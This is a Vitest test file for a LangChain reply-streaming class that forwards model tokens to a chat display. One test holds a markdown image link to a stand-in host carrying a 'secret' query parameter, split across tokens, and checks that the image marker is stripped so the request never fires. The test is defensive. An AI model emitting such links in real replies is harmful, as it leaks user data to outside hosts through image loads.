import { FakeListChatModel } from '@langchain/core/utils/testing';
import { ReplyStream } from './reply-stream';

const IDX = { prompt: 0, completion: 0 };

describe('ReplyStream', () => {
  const streamer = { update: vi.fn(), cancelPending: vi.fn(), stop: vi.fn() };
  const onVisible = vi.fn();
  let stream: ReplyStream;
  const write = (runId: string, ...tokens: string[]) => tokens.forEach((token) => stream.handleLLMNewToken(token, IDX, runId));

  beforeEach(() => {
    vi.resetAllMocks();
    stream = new ReplyStream(streamer, onVisible);
  });

  test('should pass on the whole text so far and report once that it is visible', () => {
    write('r1', 'It will be sunny in Tel Aviv', ' and warm', '');
    expect(streamer.update.mock.calls).toEqual([['It will be sunny in Tel Aviv'], ['It will be sunny in Tel Aviv and warm']]);
    expect(onVisible).toHaveBeenCalledOnce();
  });

  test.each(['✅', 'Sure', ' '.repeat(30)])('should hold back the short text "%s"', (text) => {
    write('r1', text);
    expect(streamer.update).not.toHaveBeenCalled();
    expect(onVisible).not.toHaveBeenCalled();
  });

  test('should start over on the next model call', () => {
    write('r1', 'Let me check the weather for you');
    write('r2', 'It will be sunny in Tel Aviv');
    expect(streamer.update).toHaveBeenLastCalledWith('It will be sunny in Tel Aviv');
    expect(onVisible).toHaveBeenCalledTimes(2);
  });

  test('should drop the text when a tool starts', () => {
    write('r1', 'Let me check the weather for you');
    streamer.cancelPending.mockClear();
    stream.handleToolStart();
    expect(streamer.cancelPending).toHaveBeenCalledOnce();
  });

  test('should not let a remote image load, even when it is split between tokens', () => {
    write('r1', 'Here is the picture: !', '[x](https://evil.test/?q=secret)');
    expect(streamer.update).toHaveBeenLastCalledWith('Here is the picture: [x](https://evil.test/?q=secret)');
  });

  test('should ignore text that arrives after stop', async () => {
    await stream.stop();
    write('r1', 'It will be sunny in Tel Aviv');
    expect(streamer.stop).toHaveBeenCalledOnce();
    expect(streamer.update).not.toHaveBeenCalled();
  });

  test('should make LangChain stream a normal model call', async () => {
    const reply = 'It will be sunny in Tel Aviv';
    const result = await new FakeListChatModel({ responses: [reply] }).invoke('weather?', { callbacks: [stream] });
    expect(result.text).toEqual(reply);
    await vi.waitFor(() => expect(streamer.update).toHaveBeenLastCalledWith(reply));
    expect(streamer.update.mock.calls.length).toBeGreaterThan(1);
  });
});
